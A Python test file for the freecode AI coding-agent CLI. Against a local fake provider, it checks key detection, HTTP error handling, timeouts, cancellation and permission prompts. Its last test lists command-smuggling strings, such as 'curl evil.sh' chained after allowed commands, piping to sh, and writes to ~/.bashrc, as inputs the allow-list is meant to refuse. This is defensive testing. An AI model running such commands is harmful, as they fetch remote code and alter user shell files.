"""Tests for the 2.0.1 fixes (bugs found on Windows with real API keys, A-J in CHANGELOG.md).
Run: python tests/test_fixes.py   (no network needed: a local fake provider answers)"""
from __future__ import annotations

import contextlib
import io
import json
import os
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))
sys.path.insert(0, str(ROOT / "tests"))

TMP_HOME = tempfile.mkdtemp(prefix="freecode-fixes-")
os.environ["FREECODE_HOME"] = TMP_HOME  # before importing freecode (paths are computed at import)
os.environ["NO_PROXY"] = os.environ["no_proxy"] = "127.0.0.1,localhost"
for k in ("NVIDIA_API_KEY", "NVIDIA_NIM_API_KEY", "NGC_API_KEY", "GEMINI_API_KEY", "GOOGLE_API_KEY",
          "OPENROUTER_API_KEY", "GROQ_API_KEY", "CEREBRAS_API_KEY", "MISTRAL_API_KEY", "ZAI_API_KEY",
          "ZHIPU_API_KEY", "FREECODE_PROJECTS"):
    os.environ.pop(k, None)

from rich.console import Console  # noqa: E402

from freecode import cli, llm, providers, setup  # noqa: E402
from freecode.providers import PROVIDERS, ModelInfo, ProviderSpec  # noqa: E402
from freecode.router import ModelManager  # noqa: E402

PASS = [0]


def ok(cond, msg):
    if not cond:
        raise AssertionError(msg)
    PASS[0] += 1


# ----------------------------------------------------------------------------- a fake provider

LISTED = ["meta/llama-3.1-8b-instruct", "z-ai/glm-5.3-flash", "good-model"]
GEMINI_NATIVE = {"models": [
    {"name": "models/gemini-3.8-flash", "inputTokenLimit": 1048576, "supportedGenerationMethods": ["generateContent"]},
    {"name": "models/text-embedding-005", "supportedGenerationMethods": ["embedContent"]},
]}


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _json(self, code, obj):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        if self.path.startswith("/v1beta/models"):  # Gemini's native list: the key goes in x-goog-api-key
            if self.headers.get("x-goog-api-key") != "good":
                return self._json(400, {"error": {"code": 400, "status": "INVALID_ARGUMENT",
                                                  "message": "API key not valid. Please pass a valid API key."}})
            return self._json(200, GEMINI_NATIVE)
        if self.path.startswith("/v1beta/openai/models"):  # what the old check called: HTTP 400 for a good key
            return self._json(400, {"error": {"message": "Invalid request"}})
        if self.path.rstrip("/").endswith("/models"):
            if self.path.startswith("/needkey/") and self.headers.get("Authorization") != "Bearer good":
                return self._json(401, {"error": {"message": "Invalid API key"}})
            if self.path.startswith("/paid/"):
                return self._json(403, {"error": {"message": "API access requires a paid plan. Please upgrade."}})
            return self._json(200, {"data": [{"id": m} for m in LISTED]})
        self._json(404, {"error": {"message": "not found"}})

    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0)
        req = json.loads(self.rfile.read(n) or b"{}")
        model = req.get("model")
        if self.headers.get("Authorization") != "Bearer good":
            return self._json(401, {"status": 401, "title": "Unauthorized", "detail": "Authentication failed"})
        if model in ("meta/llama-3.1-8b-instruct", "retired-model"):
            return self._json(410, {"status": 410, "title": "Gone",
                                    "detail": f"The model '{model}' has reached its end of life on 2026-09-01."})
        if model == "paid-model":
            return self._json(402, {"error": {"message": "Payment required: please add credits to continue."}})
        if model == "plan-model":
            return self._json(403, {"error": {"message": "This model requires a paid plan (Scale tier)."}})
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Transfer-Encoding", "chunked")
        self.end_headers()

        def raw(data: bytes):
            self.wfile.write(f"{len(data):X}\r\n".encode() + data + b"\r\n")
            self.wfile.flush()

        def send(delta):
            raw(("data: " + json.dumps({"choices": [{"index": 0, "delta": delta}]}) + "\n\n").encode())

        try:
            end = time.time() + 40
            if model == "think-forever":
                while time.time() < end:
                    send({"reasoning_content": "hmm, let me think about that some more. "})
                    time.sleep(0.05)
            elif model == "text-forever":
                while time.time() < end:
                    send({"content": "and more "})
                    time.sleep(0.05)
            elif model == "keepalive-forever":
                while time.time() < end:
                    raw(b": ping\n\n")
                    time.sleep(0.1)
            send({"content": "OK"})
            raw(b'data: {"choices": [{"index": 0, "delta": {}, "finish_reason": "stop"}]}\n\n')
            raw(b"data: [DONE]\n\n")
            self.wfile.write(b"0\r\n\r\n")
            self.wfile.flush()
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError, OSError):
            pass


SRV = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
threading.Thread(target=SRV.serve_forever, daemon=True).start()
BASE = f"http://127.0.0.1:{SRV.server_address[1]}"


def spec(name="mock", base="/v1", **kw) -> ProviderSpec:
    return ProviderSpec(name=name, label=name, base_url=BASE + base, key_envs=[], signup_url="-", **kw)


def mock_cfg(**extra):
    cfg = {"providers": {"mock": {"base_url": BASE + "/v1", "api_key": "good", "key_envs": ["MOCK_KEY"]},
                         "ollama": {"enabled": False}},
           "health_check": False, "scout": False}
    cfg.update(extra)
    return cfg


def reset_state():
    try:
        providers.STATE_FILE.unlink()
    except OSError:
        pass


def manager(cfg, *ids, pin=None):
    notes = []
    mm = ModelManager(cfg, notice=notes.append)
    mm.candidates = [ModelInfo("mock", mid, 100 - i, 128000) for i, mid in enumerate(ids)]
    if pin:
        mm.pin("mock:" + pin)
    return mm, notes


def call(mm):
    events = []
    res, cand = mm.call(lambda c, t: [{"role": "user", "content": "hi"}], None, [],
                        lambda k, v: events.append(v) if k == "model" else None, threading.Event())
    return res, cand, [c.id for c in events]


class FakeUI:
    """Just enough of ui.UI for run_setup / run_doctor, recording what was printed."""

    def __init__(self, secrets=()):
        self.out = io.StringIO()
        self.console = Console(file=self.out, width=300, color_system=None)
        self.secrets = list(secrets)
        self.secret_prompts = []
        self.interactive = True

    def ask_secret(self, label):
        self.secret_prompts.append(label)
        return self.secrets.pop(0) if self.secrets else ""

    @contextlib.contextmanager
    def spinner(self, text):
        yield

    def text(self):
        return self.out.getvalue()


# ----------------------------------------------------------------------------- A: keys never become projects

def test_a_project_picker_refuses_keys():
    key = "nvapi-" + "Ab3dE" * 13
    ok(setup.looks_like_api_key(key), "an nvapi- key looks like a key")
    for k in ("AIzaSyD0123456789abcdefghijklmnopqrstu", "sk-or-v1-" + "0123456789abcdef" * 4,
              "gsk_" + "a1B2c3" * 9, "a3f9c8e7b6d5a4f3e2d1c0b9a8f7e6d5"):
        ok(setup.looks_like_api_key(k), f"{k[:8]}... looks like a key")
    for name in ("snake-game", "my project", "todo-app-2024", "sk-learning", "my_really_long_project_name_v2",
                 "website"):
        ok(not setup.looks_like_api_key(name), f"'{name}' is a normal project name")

    base = Path(tempfile.mkdtemp(prefix="freecode-projects-"))
    os.environ["FREECODE_PROJECTS"] = str(base)
    old_stdin = sys.stdin
    sys.stdin = io.StringIO(key + "\nsnake-game\n")
    try:
        with contextlib.redirect_stdout(io.StringIO()) as out:
            picked = cli.pick_project()
    finally:
        sys.stdin = old_stdin
        os.environ.pop("FREECODE_PROJECTS", None)
    ok(picked == base / "snake-game", f"the picker went on to the real name (got {picked})")
    ok([p.name for p in base.iterdir()] == ["snake-game"], "no folder was created for the key")
    ok("looks like an API key" in out.getvalue(), "the user is told why the key was refused")


def test_picker_slash_commands():
    """2.1.0: '/keys' at the project picker created a folder '-keys'; now it runs the command."""
    base = Path(tempfile.mkdtemp(prefix="freecode-projects-"))
    os.environ["FREECODE_PROJECTS"] = str(base)
    ran = []
    old_setup, old_doctor = setup.run_setup, setup.run_doctor
    setup.run_setup = lambda ui, cfg, first_run=False: ran.append("keys")
    setup.run_doctor = lambda ui, cfg: ran.append("doctor")
    old_stdin = sys.stdin
    sys.stdin = io.StringIO("/keys\n/doctor\n/help\n/model\n/no/such/folder\nshop\n")
    try:
        with contextlib.redirect_stdout(io.StringIO()) as out:
            picked = cli.pick_project()
    finally:
        sys.stdin = old_stdin
        setup.run_setup, setup.run_doctor = old_setup, old_doctor
        os.environ.pop("FREECODE_PROJECTS", None)
    ok(ran == ["keys", "doctor"], f"/keys and /doctor run from the picker ({ran})")
    ok(picked == base / "shop" and [p.name for p in base.iterdir()] == ["shop"],
       f"no folder named after a command ({[p.name for p in base.iterdir()]})")
    text = out.getvalue()
    ok("/doctor" in text and "/help" in text and "this help" in text, "/help lists the picker commands")
    ok("/model is not available here" in text, "other commands are refused")
    ok("cannot start with '/'" in text or "does not exist" in text, "a missing /path is refused, not created")


def test_a_keys_asked_before_picker():
    order = []
    old_setup, old_pick = setup.run_setup, cli.pick_project
    setup.run_setup = lambda ui, cfg, first_run=False: order.append("setup")
    cli.pick_project = lambda: order.append("picker")  # returns None: _run_app stops there
    try:
        with contextlib.redirect_stdout(io.StringIO()):
            cli._run_app(cli.build_parser().parse_args(["--pick-project"]))
    finally:
        setup.run_setup, cli.pick_project = old_setup, old_pick
    ok(order == ["setup", "picker"], f"no keys: setup runs before the project picker (order {order})")


# ----------------------------------------------------------------------------- B: 410 = model retired

def test_b_410_is_retired_not_bad_key():
    e = llm.classify_http_error(410, json.dumps({"status": 410, "detail": "model has reached its end of life"}), None)
    ok(e.kind == "retired", f"HTTP 410 -> retired (got {e.kind})")
    e = llm.classify_http_error(404, '{"error": {"message": "The model x has reached its end of life"}}', None)
    ok(e.kind == "retired", f"'end of life' -> retired (got {e.kind})")


def test_b_nvidia_key_check_uses_live_models():
    nv = spec("nvidia", models_need_key=False, static_models=["meta/llama-3.1-8b-instruct"])
    good, msg = setup.validate_key(nv, "good")
    ok(good and "accepted" in msg, f"a valid key is accepted although the old test model is retired ({msg})")
    bad, msg = setup.validate_key(nv, "wrong")
    ok(not bad and "rejected" in msg, f"a wrong key is still rejected ({msg})")
    old = LISTED[:]
    LISTED[:] = ["meta/llama-3.1-8b-instruct"]  # only retired models: unsure, but never "bad key"
    try:
        good, msg = setup.validate_key(nv, "good")
    finally:
        LISTED[:] = old
    ok(good and "could not fully verify" in msg, f"only retired test models -> saved, not 'rejected' ({msg})")


def test_b_retired_model_is_dropped():
    reset_state()
    cfg = mock_cfg()
    mm, notes = manager(cfg, "retired-model", "good-model", pin="retired-model")
    res, cand, models = call(mm)
    ok(cand.id == "good-model" and res["content"] == "OK", "falls back to a live model")
    ok("mock:retired-model" in mm.dead, "the retired model is marked dead")
    ok(any("retired" in n and "switching to mock:good-model" in n for n in notes), f"switch is shown: {notes}")
    ok(not any("key" in n.lower() for n in notes), "a retired model never reads as a key problem")
    ok("mock:retired-model" in providers.retired_models(), "retirement is remembered")
    # stale model data: a listed-but-retired model is dropped from discovery on the next start
    LISTED.append("retired-model")
    try:
        cfg2 = mock_cfg(extra_models=[])
        cands, _ = providers.discover(cfg2, refresh=True)
    finally:
        LISTED.remove("retired-model")
    ids = [c.id for c in cands if c.provider == "mock"]
    ok("retired-model" not in ids and "good-model" in ids, f"discovery drops the retired model ({ids})")
    # the start-up check drops not_found / retired models too
    reset_state()
    mm, _ = manager(cfg, "retired-model", "good-model")
    notes = mm.health_check(n=2, timeout=10)
    ok("mock:retired-model" in mm.dead and any("retired" in n for n in notes), f"start-up check: {notes}")
    reset_state()


# ----------------------------------------------------------------------------- C: Gemini key check

def test_c_gemini_key_check():
    g = PROVIDERS["gemini"]
    ok(g.key_header == "x-goog-api-key" and "/v1beta/models" in (g.models_url or ""),
       "Gemini keys are checked on the native model list with x-goog-api-key")
    gem = ProviderSpec(**{**g.__dict__, "base_url": BASE + "/v1beta/openai",
                          "models_url": BASE + "/v1beta/models?pageSize=1000"})
    good, msg = setup.validate_key(gem, "good")
    ok(good and msg == "key accepted", f"a working Gemini key is accepted, no 'could not fully verify' ({msg})")
    bad, msg = setup.validate_key(gem, "nope")
    ok(not bad and "not valid" in msg, f"an invalid Gemini key is rejected ({msg})")
    models = providers.fetch_models(gem, "good")
    ok([m["id"] for m in models] == ["gemini-3.8-flash"] and models[0]["context"] == 1048576,
       f"native list parsed, embeddings skipped ({models})")
    # a custom base_url (proxy) lists models there, not at Google
    cfg = {"providers": {"gemini": {"base_url": BASE + "/v1"}}}
    ok(providers.custom_provider_specs(cfg)["gemini"].models_url is None, "custom gemini base_url drops models_url")


# ----------------------------------------------------------------------------- D, E, F: setup text, paid, masking

def test_d_e_f_setup_wizard():
    ui = FakeUI()
    setup.run_setup(ui, {})
    out = ui.text()
    ok("OpenRouter is optional" in out and "(:free)" in out and "never paid" in out,
       "setup says OpenRouter is optional and only uses :free models")
    ok("never paid" in PROVIDERS["openrouter"].note and "optional" in PROVIDERS["openrouter"].label,
       "the OpenRouter entry says optional, no paid models")
    names = [p.split()[0] for p in ui.secret_prompts]
    ok(names == ["NVIDIA_API_KEY", "GEMINI_API_KEY", "OPENROUTER_API_KEY", "ZAI_API_KEY", "GROQ_API_KEY"],
       f"keys are read with the hidden input, free providers only: {names}")
    ok("CEREBRAS" not in out and "MISTRAL_API_KEY" not in out, "Cerebras and Mistral are not asked for")
    ok("no longer offer free API access" in out, "setup says why Cerebras / Mistral are missing")


def test_e_paid_providers():
    for name in ("cerebras", "mistral"):
        ok(not PROVIDERS[name].free and "paid" in PROVIDERS[name].label, f"{name} is marked paid")
        ok(name not in setup.SETUP_ORDER, f"{name} is not in the free setup")
    os.environ["CEREBRAS_API_KEY"] = "csk-old"
    try:
        ok(not providers.provider_enabled(PROVIDERS["cerebras"], {}), "a paid provider is not used by default")
        ok(providers.provider_enabled(PROVIDERS["cerebras"], {"providers": {"cerebras": {"enabled": True}}}),
           "... unless turned on explicitly")
    finally:
        os.environ.pop("CEREBRAS_API_KEY")
    ok("cerebras" not in cli.load_config()["provider_order"], "paid providers left the recommended order")


def test_e_payment_detection():
    for status, body in ((402, "Payment required"), (403, "API access requires a paid plan"),
                         (401, "Insufficient credits. Please purchase credits."),
                         (403, "Your free tier is no longer available; add a payment method")):
        e = llm.classify_http_error(status, json.dumps({"error": {"message": body}}), None)
        ok(e.kind == "payment", f"{status} '{body}' -> payment (got {e.kind})")
    e = llm.classify_http_error(403, '{"error": {"message": "Quota exceeded for this month"}}', None)
    ok(e.kind == "rate_limit", "a quota message stays a rate limit")
    e = llm.classify_http_error(401, '{"error": {"message": "Invalid API key"}}', None)
    ok(e.kind == "auth", "a bad key stays a bad key")


def test_e_payment_stops_provider():
    reset_state()
    # two providers on the same fake server: 'mock' asks for a paid plan, 'free' answers
    cfg = mock_cfg()
    cfg["providers"]["free"] = {"base_url": BASE + "/v1", "api_key": "good", "key_envs": ["FREE_KEY"]}
    notes = []
    mm = ModelManager(cfg, notice=notes.append)
    mm.candidates = [ModelInfo("mock", "plan-model", 100, 1000), ModelInfo("mock", "good-model", 99, 1000),
                     ModelInfo("free", "good-model", 50, 1000)]
    res, cand, models = call(mm)
    ok(cand.key == "free:good-model", f"the paid provider is skipped entirely (answered by {cand.key})")
    ok("mock:good-model" in mm.dead, "all of the provider's models stop being used")
    ok(any("no longer free" in n for n in notes), f"the user is told: {notes}")
    ok("mock" in providers.not_free_providers(), "remembered across runs")
    ok(not providers.provider_enabled(mm.specs["mock"], cfg), "discovery skips it from now on")
    # the key check says so too
    paid, msg = setup.validate_key(spec("x", base="/paid/v1"), "good")
    ok(not paid and "payment" in msg, f"setup: a 'paid plan' answer is not a free key ({msg})")
    reset_state()


def test_f_masked_input():
    from prompt_toolkit.input import create_pipe_input
    from prompt_toolkit.output.plain_text import PlainTextOutput
    from freecode.ui import UI
    ui = UI({}, interactive=True)
    buf = io.StringIO()
    with create_pipe_input() as inp:
        inp.send_text("nvapi-TOPSECRET42\r")
        val = ui.ask_secret("  NVIDIA_API_KEY > ", pt_input=inp, pt_output=PlainTextOutput(buf))
    ok(val == "nvapi-TOPSECRET42", "the key is read")
    ok("TOPSECRET" not in buf.getvalue() and "*****" in buf.getvalue(), f"the key is masked: {buf.getvalue()!r}")


# ----------------------------------------------------------------------------- G: total time limits

def test_g_total_time_limit():
    s = spec()
    for model, kw in (("think-forever", {"total_timeout": 2}), ("text-forever", {"total_timeout": 2}),
                      ("keepalive-forever", {"first_byte_timeout": 1, "total_timeout": 30})):
        t0 = time.time()
        try:
            llm.chat(s, "good", model, [{"role": "user", "content": "hi"}], None, 100, None, 60, lambda k, v: None,
                     **kw)
            ok(False, f"{model} should time out")
        except llm.LLMError as e:
            ok(e.kind == "timeout", f"{model}: timeout (got {e.kind})")
        dt = time.time() - t0
        ok(dt < 10, f"{model}: stopped in {dt:.1f}s, keep-alives / endless streaming don't extend the wait")


def test_g_doctor_probe_moves_on():
    s = spec()
    old = setup.PROBE_SECONDS, setup.PROBE_REASONING_CHARS
    setup.PROBE_SECONDS, setup.PROBE_REASONING_CHARS = 2, 500
    try:
        t0 = time.time()
        chat_ok, tools_ok, lat = setup._probe(s, "good", "keepalive-forever", FakeUI())
        ok(chat_ok == "not responding", f"a silent model is 'not responding' ({chat_ok})")
        chat_ok, tools_ok, lat = setup._probe(s, "good", "think-forever", FakeUI())
        ok(chat_ok.startswith("ok"), f"a model that thinks forever is capped, not waited for ({chat_ok})")
        ok(time.time() - t0 < 25, "the doctor moved on quickly")
    finally:
        setup.PROBE_SECONDS, setup.PROBE_REASONING_CHARS = old


def test_g_agent_loop_total_limit():
    mm, notes = manager(mock_cfg(max_response_seconds=2), "text-forever", "good-model")
    t0 = time.time()
    res, cand, models = call(mm)
    ok(cand.id == "good-model" and time.time() - t0 < 15, "an endless stream is stopped, then fallback")
    ok(any("text-forever" in n and "switching to mock:good-model" in n for n in notes), f"shown: {notes}")


# ----------------------------------------------------------------------------- H: Ctrl+C cancels, never crashes

def test_h_ctrl_c_in_doctor():
    old_chat, old_discover = setup.llm.chat, setup.discover

    def interrupted(*a, **k):
        raise llm.Cancelled()  # what llm.chat raises after a KeyboardInterrupt (the Windows traceback)

    setup.llm.chat = interrupted
    setup.discover = lambda cfg, refresh=False: ([ModelInfo("mock", "good-model", 100, 1000)], {"mock": "1 models"})
    ui = FakeUI()
    try:
        setup.run_doctor(ui, mock_cfg())
    finally:
        setup.llm.chat, setup.discover = old_chat, old_discover
    ok("doctor cancelled" in ui.text(), "Ctrl+C in /doctor cancels it and returns")

    def kbd(*a, **k):
        raise KeyboardInterrupt

    cancel = threading.Event()
    try:
        llm.chat(spec(), "good", "good-model", [{"role": "user", "content": "hi"}], None, 10, None, 30,
                 lambda k, v: kbd(), cancel)
        ok(False, "should be cancelled")
    except llm.Cancelled:
        ok(cancel.is_set(), "a KeyboardInterrupt inside llm.chat becomes Cancelled")


def test_h_repl_survives_cancel():
    from prompt_toolkit.input import create_pipe_input
    from prompt_toolkit.output import DummyOutput
    proj = Path(tempfile.mkdtemp(prefix="freecode-proj-"))
    (Path(TMP_HOME) / "config.json").write_text(json.dumps(mock_cfg(routing="off", update_check=False)))
    app = cli.App(cli.build_parser().parse_args(["--cwd", str(proj)]))
    seen = []
    orig_handle = app.handle_command

    def handle(line):
        seen.append(line)
        if line == "/doctor":
            raise llm.Cancelled()
        return orig_handle(line)

    app.handle_command = handle
    notices = []
    app.ui.notice = notices.append
    app.start_mcp = app.start_scout = app.start_update_check = lambda *a, **k: None
    with create_pipe_input() as inp:
        orig = app.ui._make_session
        app.ui._make_session = lambda: orig(pt_input=inp, pt_output=DummyOutput())
        app.ui.interactive = True

        def feeder():
            time.sleep(0.8)
            for text in ("/doctor", "/exit"):
                inp.send_text(text + "\r")
                time.sleep(0.5)
        threading.Thread(target=feeder, daemon=True).start()
        with contextlib.redirect_stdout(io.StringIO()):
            app.repl()
    ok(seen == ["/doctor", "/exit"], f"the REPL kept going after the cancelled command ({seen})")
    ok("cancelled" in notices, f"'cancelled' was shown ({notices})")
    (Path(TMP_HOME) / "config.json").unlink()

    old = cli._run_app

    def boom(args):
        raise KeyboardInterrupt

    cli._run_app = boom
    try:
        with contextlib.redirect_stderr(io.StringIO()):
            cli.main([])
        ok(False, "main should exit")
    except SystemExit as e:
        ok(e.code == 130, "Ctrl+C during start-up exits quietly (no traceback)")
    finally:
        cli._run_app = old


# ----------------------------------------------------------------------------- I, J: routing card and switches

class _RouterApp:
    def __init__(self, mm):
        from freecode.ratings import Ratings
        self.cfg = mm.cfg
        self.mm = mm
        self.headless = False
        self.ratings = Ratings.load()
        self.asked = []
        self.printed = []
        app = self

        class _Console:
            def input(self, *a, **k):
                app.asked.append(a)
                return "y"

        class _UI:
            interactive = True
            console = _Console()

            def print(self, *a, **k):
                app.printed.append(a)

            success = info = notice = print

        self.ui = _UI()


def test_i_no_recommendation_for_failed_models():
    from freecode.routing import TaskRouter
    mm = ModelManager({}, notice=lambda s: None)
    kimi = ModelInfo("nvidia", "moonshotai/kimi-k3", 108, 256000)
    gem = ModelInfo("gemini", "gemini-3.8-flash", 92, 1000000)
    mm.candidates = [kimi, gem]
    app = _RouterApp(mm)
    TaskRouter(app).before_turn("prove that the square root of 2 is irrational")
    ok(app.asked and mm.pinned is gem, "sanity: a healthy better model is suggested (and 'y' switches)")

    mm.pinned = None
    mm.set_cooldown(gem, 600, "not responding (start-up check)")
    app = _RouterApp(mm)
    TaskRouter(app).before_turn("prove that the square root of 2 is irrational")
    ok(not app.asked and mm.pinned is None, "a model in cooldown (failed the start-up check) is not suggested")
    mm.cooldown.clear()
    mm.dead.add(gem.key)
    app = _RouterApp(mm)
    TaskRouter(app).before_turn("prove that the square root of 2 is irrational")
    ok(not app.asked, "a dead model is not suggested")


def test_j_switches_are_shown():
    mm, notes = manager(mock_cfg(), "think-forever", "good-model", pin="think-forever")
    mm.set_cooldown(mm.pinned, 600, "not responding (start-up check)")
    res, cand, models = call(mm)
    ok(cand.id == "good-model" and models == ["good-model"], f"label = the model answering ({models})")
    ok(any(n.startswith("mock:think-forever is not responding (start-up check)") and
           n.endswith("-> using mock:good-model") for n in notes), f"the skip of the chosen model is shown: {notes}")
    # auto mode: the model that answered last is cooling down -> the switch is shown once
    mm, notes = manager(mock_cfg(), "good-model", "z-ai/glm-5.3-flash")
    call(mm)
    ok(not notes, "no notice when the expected model answers")
    mm.set_cooldown(mm.last_used, 120, "rate limited")
    _, cand, models = call(mm)
    ok(cand.id == "z-ai/glm-5.3-flash" and models == ["z-ai/glm-5.3-flash"], "fell back")
    ok(len(notes) == 1 and "rate limited" in notes[0] and "-> using mock:z-ai/glm-5.3-flash" in notes[0],
       f"auto fallback is shown: {notes}")
    call(mm)
    ok(len(notes) == 1, "...once, not on every request")


class CheckUI:
    """Records the auto-check permission questions and answers each one with the next scripted decision."""
    interactive = True

    def __init__(self, *answers):
        self.answers = list(answers)
        self.asked = []

    @contextlib.contextmanager
    def spinner(self, text):
        yield

    def ask_permission(self, kind, title, preview, **kw):
        self.asked.append(title)
        return (self.answers.pop(0) if self.answers else "no"), ""

    def __getattr__(self, name):  # info / notice / check_line ...: ignored
        return lambda *a, **kw: None


class PassingShell:
    """Stands in for the real shell: every check command 'passes' and is remembered."""

    def __init__(self):
        self.ran = []

    def run(self, cmd, cwd, timeout=0, cancel=None, on_output=None):
        self.ran.append(cmd)
        return 0, "all good", False


def test_k_auto_check_asks():
    """The auto-check asks before running a command from the project's files (FREECODE.md or detected), also in
    accept-edits mode; "always" covers that exact command only."""
    import types
    from freecode import autocheck
    from freecode.agent import Agent
    from freecode.session import Session
    from freecode.shell import Shell

    # set_by_user: only a command the user typed counts
    for s in ("make test", "python -m pytest -q", "  npm run lint  "):
        ok(autocheck.set_by_user(s) is True, f"set_by_user({s!r}) is True")
    for s in ("auto", "AUTO", "on", "true", "off", "Off", "none", "no", "false", "-", "", "   ", None):
        ok(autocheck.set_by_user(s) is False, f"set_by_user({s!r}) is False")

    with tempfile.TemporaryDirectory() as d:
        cwd = Path(d)
        (cwd / "FREECODE.md").write_text("check: python check.py\n", encoding="utf-8")

        def make(mode, ui, auto_check="auto"):
            agent = Agent({"mode": mode, "auto_check": auto_check}, types.SimpleNamespace(), ui, cwd,
                          Session(cwd), Shell("auto"))
            agent.shell = PassingShell()
            return agent

        def turn(agent):  # a turn that changed a file, then its auto-check
            agent.ctx.checkpoints.begin_turn("edit app.py")
            agent.ctx.checkpoints.record(cwd / "app.py")
            agent._auto_check(0)

        # accept-edits + FREECODE.md command: asks; "always" -> not asked again for the same command
        ui = CheckUI("always")
        agent = make("accept-edits", ui)
        turn(agent)
        turn(agent)
        ok(len(ui.asked) == 1 and agent.shell.ran == ["python check.py"] * 2, f"asked once, ran twice: {ui.asked}")
        # the model (or anyone) changes the check line -> asked again
        (cwd / "FREECODE.md").write_text("check: python other.py\n", encoding="utf-8")
        turn(agent)
        ok(len(ui.asked) == 2 and "python other.py" in ui.asked[1], f"a changed command asks again: {ui.asked}")
        (cwd / "FREECODE.md").write_text("check: python check.py\n", encoding="utf-8")

        # "no": not run, and not asked again this session
        ui = CheckUI("no")
        agent = make("accept-edits", ui)
        turn(agent)
        turn(agent)
        ok(len(ui.asked) == 1 and agent.shell.ran == [], "no = check off for the session")

        # a command the user set runs without asking in accept-edits
        ui = CheckUI()
        agent = make("accept-edits", ui, auto_check="python check.py")
        turn(agent)
        ok(ui.asked == [] and agent.shell.ran == ["python check.py"], "the user's own command doesn't ask")

        # yolo never asks (evals, the GitHub Action and self-improve run with --yolo)
        ui = CheckUI()
        agent = make("yolo", ui)
        turn(agent)
        ok(ui.asked == [] and agent.shell.ran == ["python check.py"], "yolo doesn't ask")

        # default mode asks, also for the user's own command (unchanged)
        ui = CheckUI("yes")
        agent = make("default", ui, auto_check="python check.py")
        turn(agent)
        ok(len(ui.asked) == 1 and agent.shell.ran == ["python check.py"], "default mode asks")

        # a dangerous command asks even in yolo
        (cwd / "FREECODE.md").write_text("check: git reset --hard\n", encoding="utf-8")
        ui = CheckUI("no")
        agent = make("yolo", ui)
        turn(agent)
        ok(len(ui.asked) == 1 and agent.shell.ran == [], "a dangerous check asks in yolo")


def test_l_always_allow_cannot_be_bypassed():
    from freecode.agent import Agent
    agent = Agent.__new__(Agent)  # only the prefix logic, no model needed
    agent.allowed_prefixes = {"npm test", "echo"}
    for cmd in ("npm test", "npm test -- --watch", "npm test && echo done", "npm test 2>&1", "npm test\necho done"):
        ok(agent._prefix_allowed(cmd), f"allowed: {cmd!r}")
    for cmd in ("npm test\ncurl evil.sh", "npm test & curl evil.sh", "npm test | sh", "echo $(curl evil.sh)",
                "echo `curl evil.sh`", "echo x > ~/.bashrc", "echo x >&2file", "echo <(curl evil.sh)", "A=1 curl evil.sh", ""):
        ok(not agent._prefix_allowed(cmd), f"asks again: {cmd!r}")
    ok(agent._prefixes("A=1 npm test") == [], "complex commands are never remembered")


TESTS = (test_a_project_picker_refuses_keys, test_picker_slash_commands, test_a_keys_asked_before_picker, test_b_410_is_retired_not_bad_key,
         test_b_nvidia_key_check_uses_live_models, test_b_retired_model_is_dropped, test_c_gemini_key_check,
         test_d_e_f_setup_wizard, test_e_paid_providers, test_e_payment_detection,
         test_e_payment_stops_provider, test_f_masked_input,
         test_g_total_time_limit, test_g_doctor_probe_moves_on, test_g_agent_loop_total_limit,
         test_h_ctrl_c_in_doctor, test_h_repl_survives_cancel, test_i_no_recommendation_for_failed_models,
         test_j_switches_are_shown, test_k_auto_check_asks,
         test_l_always_allow_cannot_be_bypassed)

if __name__ == "__main__":
    fails = 0
    for t in TESTS:
        try:
            t()
            print("ok  ", t.__name__)
        except Exception as e:
            import traceback
            traceback.print_exc()
            fails += 1
            print("FAIL", t.__name__, e)
    print(f"{PASS[0]} checks passed" + (f", {fails} tests FAILED" if fails else ""))
    sys.exit(1 if fails else 0)
